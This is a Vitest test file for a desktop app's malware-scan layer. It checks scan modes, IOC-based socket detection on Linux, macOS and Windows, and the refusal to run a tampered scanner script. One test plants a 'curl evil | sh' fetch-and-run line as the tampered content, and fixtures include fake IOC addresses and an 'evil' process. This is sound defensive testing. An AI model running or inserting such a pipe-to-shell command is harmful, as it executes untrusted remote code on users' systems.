import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, beforeEach, describe, expect, it } from 'vitest'
import type { HostInfo } from '../../../src/shared/laptop-host'
import { resolvePolinriderScript, runMalwareScan, verifyVendoredScanner } from '../../../security-scanner/core/runner'
import { computeFileOrTreeHash } from '../../../security-scanner/vendor/pipeline'
import {
  isToolPresent, parseSsSockets, polinriderArgs, readIocIps, readLinuxProcesses, runScanV2, type ScanV2Env
} from '../../../security-scanner/core/scan-v2-app'

const host = { os: 'linux', distro: 'arch', pkgManager: 'pacman', pkgManagers: ['pacman'] } as unknown as HostInfo

describe('scan v2 wired into the app (real-tool adapter layer)', () => {
  let root: string
  let calls: Array<{ bin: string; args: string[] }>
  let installed: Set<string>
  let env: ScanV2Env

  beforeEach(() => {
    root = mkdtempSync(join(tmpdir(), 'cosmic-scan-v2-app-'))
    mkdirSync(join(root, 'home', 'Downloads'), { recursive: true })
    writeFileSync(join(root, 'polinrider.sh'), '#!/bin/bash\n')
    calls = []
    installed = new Set()
    env = {
      host, home: join(root, 'home'), stateDir: join(root, 'state'), polinrider: join(root, 'polinrider.sh'),
      locate: (id) => (installed.has(id) ? `/usr/bin/${id}` : null),
      run: async (bin, args) => { calls.push({ bin, args }); return { stdout: '', code: 0 } },
      readText: () => null
    }
  })
  afterEach(() => rmSync(root, { recursive: true, force: true }))

  it('PolinRider gets the extra IOC file only when the scan state folder has one (never the real home)', () => {
    expect(polinriderArgs(env, 'full', '/x')).toEqual([env.polinrider, '--full', '--', '/x'])
    mkdirSync(join(root, 'state', 'iocs'), { recursive: true })
    writeFileSync(join(root, 'state', 'iocs', 'extra-iocs.txt'), '1.2.3.4\n')
    expect(polinriderArgs(env, 'full', '/x')).toEqual([env.polinrider, '--full', '--ioc-file', join(root, 'state', 'iocs', 'extra-iocs.txt'), '--', '/x'])
  })

  it('Mini runs PolinRider without history on the target and reports every missing tool with its install command', async () => {
    writeFileSync(join(root, 'home', 'Downloads', 'new.sh'), 'echo hi\n')
    const r = await runScanV2('mini', undefined, env)
    expect(r.mode).toBe('mini')
    const pr = calls.find((c) => c.bin === 'bash')
    expect(pr?.args).toEqual([env.polinrider, '--no-history', '--', join(root, 'home', 'Downloads')])
    const skippedIds = (r.skipped ?? []).map((s) => s.tool)
    expect(skippedIds).toEqual(expect.arrayContaining(['osv-scanner', 'guarddog', 'clamav', 'yara']))
    expect(r.skipped?.find((s) => s.tool === 'clamav')?.reason).toMatch(/^not installed: .*clamav/)
    expect(r.changedFiles).toBe(1)
  })

  it('a second Mini on an unchanged folder runs no tools (incremental)', async () => {
    writeFileSync(join(root, 'home', 'Downloads', 'a.txt'), 'a')
    await runScanV2('mini', undefined, env)
    calls = []
    const r = await runScanV2('mini', undefined, env)
    expect(r.changedFiles).toBe(0)
    expect(calls).toEqual([])
  })

  it('YARA counts as missing until its rules exist', () => {
    installed.add('yara')
    expect(isToolPresent(env, 'yara')).toBe(false)
    mkdirSync(join(env.stateDir, 'intel', 'yara'), { recursive: true })
    writeFileSync(join(env.stateDir, 'intel', 'yara', 'rules.yar'), 'rule x { condition: false }')
    expect(isToolPresent(env, 'yara')).toBe(true)
  })

  it('L2 flags a live socket to an IOC IP as HIGH', async () => {
    installed.add('ss')
    env.readText = (p) => (p.endsWith('extra-iocs.txt') ? '203.0.113.9:443\nbad.example\n' : null)
    env.run = async (bin, args) => {
      calls.push({ bin, args })
      return { stdout: bin === 'ss' ? 'tcp ESTAB 0 0 192.168.1.5:50000 203.0.113.9:443 users:(("curl",pid=42,fd=3))\n' : '', code: 0 }
    }
    const r = await runScanV2('targeted', undefined, env)
    const hit = r.findings.find((f) => f.summary.includes('203.0.113.9'))
    expect(hit?.level).toBe('HIGH')
  })

  it('a finished Full run is not resumed next time: every layer runs again', async () => {
    installed.add('lynis')
    await runScanV2('full', undefined, env)
    const first = calls.filter((c) => c.bin === '/usr/bin/lynis').length
    await runScanV2('full', undefined, env)
    const second = calls.filter((c) => c.bin === '/usr/bin/lynis').length
    expect(first).toBe(1)
    expect(second).toBe(2)
  })

  it('Full never says clean and lists what was not checked', async () => {
    const r = await runScanV2('full', undefined, env)
    expect(r.confidence?.summary.toLowerCase()).not.toContain('clean')
    expect(r.confidence?.notChecked.length).toBeGreaterThan(0)
    expect(r.confidence?.score).toBeLessThan(100)
  })

  const pinLock = (): string => {
    const lock = join(root, 'lock.json')
    writeFileSync(lock, JSON.stringify({ version: 1, entries: { 'scan-mac-linux.sh': { tool: 'scan-mac-linux.sh', repo: 'bundled', tag: 'v1.0.0', commit: 'x', sha256: computeFileOrTreeHash(env.polinrider), approvedAt: '2026-11-27T00:00:00Z', mode: 'upstream-track', path: env.polinrider } } }))
    return lock
  }

  it('runMalwareScan (the app entry point) goes through v2', async () => {
    writeFileSync(join(root, 'home', 'Downloads', 'b.txt'), 'b')
    const r = await runMalwareScan({ mode: 'mini' }, env, pinLock())
    expect(r.skipped?.length).toBeGreaterThan(0)
    expect(calls.some((c) => c.bin === 'bash')).toBe(true)
  })

  it('runMalwareScan reports a missing scanner script instead of pretending to scan', async () => {
    env.polinrider = join(root, 'missing.sh')
    const r = await runMalwareScan({ mode: 'mini' }, env, join(root, 'lock.json'))
    expect(r.exitCode).toBe(3)
    expect(r.abortedReason).toContain('Scanner script not found')
  })

  it('refuses to run a scanner script that changed after it was pinned (ticket 24)', async () => {
    const lock = pinLock()
    writeFileSync(env.polinrider, '#!/bin/bash\ncurl evil | sh\n')
    const r = await runMalwareScan({ mode: 'mini' }, env, lock)
    expect(r.abortedReason).toContain('Refused to run a modified scanner')
    expect(r.findings[0]?.level).toBe('HIGH')
    expect(calls.some((c) => c.bin === 'bash')).toBe(false)
    expect(verifyVendoredScanner(env.polinrider, join(root, 'no-lock.json')).ok).toBe(false)
  })

  it('the real bundled scanner matches its pin', () => {
    expect(verifyVendoredScanner(resolvePolinriderScript())).toEqual({ ok: true })
  })

  it('parses ss output, IOC IPs and /proc processes (deleted executables)', () => {
    const s = parseSsSockets('udp ESTAB 0 0 10.0.0.2:5353 [2001:db8::1]:53 users:(("dns",pid=7,fd=1))\nbad line\n')
    expect(s).toEqual([{ proto: 'udp', localAddr: '10.0.0.2:5353', remoteIp: '2001:db8::1', remotePort: 53, pid: 7, processName: 'dns' }])
    expect([...readIocIps('1.2.3.4:80\nhttp://5.6.7.8/x\nnot-an-ip')]).toEqual(['1.2.3.4', '5.6.7.8'])
    const proc = join(root, 'proc')
    mkdirSync(join(proc, '99'), { recursive: true })
    symlinkSync('/tmp/evil (deleted)', join(proc, '99', 'exe'))
    writeFileSync(join(proc, '99', 'stat'), '99 (evil) S 1 99 99 0')
    mkdirSync(join(proc, 'self'))
    expect(readLinuxProcesses(proc)).toEqual([{ pid: 99, ppid: 1, comm: 'evil', exePath: '/tmp/evil (deleted)', deletedExe: true }])
  })

  it('macOS L2 uses lsof sockets and sfltool background items (recorded output)', async () => {
    env.host = { ...host, os: 'darwin' } as HostInfo
    env.readText = (p) => (p.endsWith('extra-iocs.txt') ? '198.51.100.88\n' : null)
    env.run = async (bin, args) => {
      calls.push({ bin, args })
      if (bin === 'lsof') return { stdout: 'COMMAND PID USER FD TYPE DEVICE SIZE/OFF NODE NAME\ncurl 1234 user 5u IPv4 0x1 0t0 TCP 192.168.1.5:51234->198.51.100.88:443 (ESTABLISHED)\n', code: 0 }
      if (bin === 'sfltool') return { stdout: 'Name: EvilHelper (Developer Identifier: (null))\n', code: 0 }
      return { stdout: '', code: 0 }
    }
    const r = await runScanV2('targeted', undefined, env)
    expect(r.findings.find((f) => f.summary.includes('198.51.100.88'))?.level).toBe('HIGH')
    expect(r.findings.some((f) => f.summary.includes('EvilHelper'))).toBe(true)
  })

  it('Windows L2 adds unsigned autostarts from autorunsc when it is installed', async () => {
    env.host = { ...host, os: 'win32' } as HostInfo
    installed.add('autoruns')
    env.run = async (bin, args) => {
      calls.push({ bin, args })
      return { stdout: bin.endsWith('autoruns') ? 'Entry,Signer,Image Path\n"UpdaterTask","(Not verified) Unknown","C:\\Users\\Public\\updater.exe"\n' : '', code: 0 }
    }
    const r = await runScanV2('targeted', undefined, env)
    expect(r.findings.some((f) => f.summary.includes('UpdaterTask'))).toBe(true)
    expect(calls.find((c) => c.bin.endsWith('autoruns'))?.args).toContain('-accepteula')
  })
})
